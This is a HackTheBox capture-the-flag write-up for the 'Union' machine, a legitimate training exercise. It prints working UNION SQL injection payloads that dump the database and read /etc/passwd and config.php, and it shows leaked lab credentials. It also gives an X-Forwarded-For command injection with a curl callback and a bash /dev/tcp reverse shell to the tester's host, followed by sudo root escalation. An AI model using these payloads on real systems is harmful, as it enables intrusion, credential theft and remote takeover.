---
title: "Union HackTheBox Writeup: UNION SQL Injection and Header RCE"
description: >-
  Union HackTheBox Medium Linux machine writeup covering SQLI (SQL Injection) -
  UNION Injection, SQLI - Read Files, HTTP Header Command Injection -
  X-FORWARDED-FOR (RCE), Abusing sudoers privilege (Priv
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - union
  - sqli-sql-injection-union-injection
  - sqli-read-files
  - abusing-sudoers-privilege-privilege-escalation
  - penetration-testing
  - privilege-escalation
---

# Union

{% embed url="https://app.hackthebox.com/machines/Union" %}

{% hint style="warning" %}
**Skills:**

* SQLI (SQL Injection) - UNION Injection
* SQLI - Read Files
* HTTP Header Command Injection - X-FORWARDED-FOR (RCE)
* Abusing sudoers privilege (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../../.gitbook/assets/image (2737).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../../.gitbook/assets/image (2738).png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.128 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2739).png" alt=""><figcaption></figcaption></figure>

**Open Port Analysis with extractPorts:**

Using the extractPorts function to in a concise format display open ports and copy them into the clipboard (80)

```bash
nmap -sCV -p80 10.10.11.128 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2740).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (2741).png" alt=""><figcaption></figcaption></figure>

### List of Files

with gobusteron will do a file enumeration with php extensions

```bash
gobuster dir -u http://10.10.11.128 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 200 -x php,txt
```

There are two files that are not externally accessible: `config.php` and `firewall.php`.

<figure><img src="../../../.gitbook/assets/image (2749).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2750).png" alt=""><figcaption></figcaption></figure>

In `index.php`, if we add a name in the form, it appears in the response.

<figure><img src="../../../.gitbook/assets/image (2742).png" alt=""><figcaption></figcaption></figure>

challenge file asks us a flag

<figure><img src="../../../.gitbook/assets/image (2762).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SQLI - UNION Injection

We intercept the request with Burp Suite and alter the variable `player`:

<figure><img src="../../../.gitbook/assets/image (2743).png" alt=""><figcaption></figcaption></figure>

```sql
jordan' union select database()-- -
```

The name of the database is `november`.

<figure><img src="../../../.gitbook/assets/image (2744).png" alt=""><figcaption></figcaption></figure>

To list all databases:

```sql
jordan' union select group_concat(schema_name) from information_schema.schemata-- -
```

Result: `mysql,information_schema,performance_schema,sys, november`

<figure><img src="../../../.gitbook/assets/image (2745).png" alt=""><figcaption></figcaption></figure>

List the tables in `november`:

```sql
jordan' union select group_concat(table_name) from information_schema.tables where table_schema='november'-- -
```

<figure><img src="../../../.gitbook/assets/image (2746).png" alt=""><figcaption></figcaption></figure>

List the columns in the `players` table:

```sql
jordan' union select group_concat(column_name) from information_schema.columns where table_schema='november' and table_name='players' -- -
```

Columns found: `player`

<figure><img src="../../../.gitbook/assets/image (2747).png" alt=""><figcaption></figcaption></figure>

**Extraction of User Data**

```sql
jordan' union select group_concat(player,':') from players-- -
```

Players found: `ippsec,celesian,big0us,luska,tinyboy`

<figure><img src="../../../.gitbook/assets/image (2748).png" alt=""><figcaption></figcaption></figure>

Flag extraction:

```sql
jordan' union select group_concat(column_name) from information_schema.columns where table_schema='november' and table_name='flag' -- -
```

<figure><img src="../../../.gitbook/assets/image (2764).png" alt=""><figcaption></figcaption></figure>

```sql
jordan' union select group_concat(one,':') from flag-- -
```

<figure><img src="../../../.gitbook/assets/image (2763).png" alt=""><figcaption></figcaption></figure>

* Flag found: `UHC{F1rst_5tep_2_Qualify}`

## **SQLI - Read Files**

Read `/etc/passwd`:

```sql
jordan' union select load_file('/etc/passwd');-- -
```

We find a `uhc` user.

<figure><img src="../../../.gitbook/assets/image (2751).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

Read `user.txt`:

```sql
jordan' union select load_file('/home/uhc/user.txt');-- -
```

<figure><img src="../../../.gitbook/assets/image (2759).png" alt=""><figcaption></figcaption></figure>

Reading `config.php`, we find database credentials:

<figure><img src="../../../.gitbook/assets/image (2761).png" alt=""><figcaption></figcaption></figure>

<pre class="language-sql"><code class="lang-sql">$servername = "127.0.0.1";
$username = "uhc";
$password = "uhc-11qual-global-pw";
<strong>$dbname = "november"
</strong></code></pre>

Reading `firewall.php`, we understand that submitting the flag opens the SSH port:

```sql

jordan' union select load_file('/var/www/html/firewall.php');-- -
```

<figure><img src="../../../.gitbook/assets/image (2765).png" alt=""><figcaption></figcaption></figure>

We submit the flag: `UHC{F1rst_5tep_2_Qualify}`.

<figure><img src="../../../.gitbook/assets/image (2766).png" alt=""><figcaption></figcaption></figure>

Port 22 is now open.<br>

<figure><img src="../../../.gitbook/assets/image (2767).png" alt=""><figcaption></figcaption></figure>

### SSH connection

We use the identified credentials to log in:

```bash
ssh uhc@10.10.11.128

uhc-11qual-global-pw
```

<figure><img src="../../../.gitbook/assets/image (2768).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### HTTP Header Command Injection - X-FORWARDED-FOR (RCE)

If you look at the `firewall.php` file, you notice that it recovers the `HTTP_X_FORWARDED_FOR` header and uses it with `sudo` to execute a command:

```php
  if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
  } else {
    $ip = $_SERVER['REMOTE_ADDR'];
  };
  system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");
?>
```

<figure><img src="../../../.gitbook/assets/image (2752).png" alt=""><figcaption></figcaption></figure>

Since this variable can be controlled via an HTTP request, we can inject an arbitrary command.

**Exploitation**

As this is an HTTP header, we can inject a command, for example using `curl` to contact our web server.

**Implementing a web server:**

```bash
python3 -m http.server 80
```

**Injection control with `curl`:**

{% code overflow="wrap" %}
```bash
curl -X GET -H 'X-FORWARDED-FOR: ;curl http://10.10.14.47/test;' --cookie "PHPSESSID=nc6hmrro5f449k38k2l6u4vcd3" 'http://10.10.11.128/firewall.php'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2753).png" alt=""><figcaption></figcaption></figure>

**Reverse Shell**

**Listen to Port 443:**

```bash
nc -nlvp 443
```

**Order to get a remote shell:**

{% code overflow="wrap" %}
```bash
curl -X GET -H 'X-FORWARDED-FOR: ;bash -c "bash -i >&/dev/tcp/10.10.14.47/443 0>&1";' --cookie "PHPSESSID=nc6hmrro5f449k38k2l6u4vcd3" 'http://10.10.11.128/firewall.php'
```
{% endcode %}

Once connected, we are the user `www-data`.

<figure><img src="../../../.gitbook/assets/image (2754).png" alt=""><figcaption></figcaption></figure>

#### Terminal Stabilization

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### SUDO - (ALL:ALL)

With the following command, we check `sudo` permissions:

```bash
sudo -l 
```

<figure><img src="../../../.gitbook/assets/image (2755).png" alt=""><figcaption></figcaption></figure>

If we see that `www-data` can execute any command as any user (`(ALL: ALL) ALL`), then we can run a root shell with:

```bash
sudo /bin/bash -p
```

<figure><img src="../../../.gitbook/assets/image (2756).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2757).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2758).png" alt=""><figcaption></figcaption></figure>
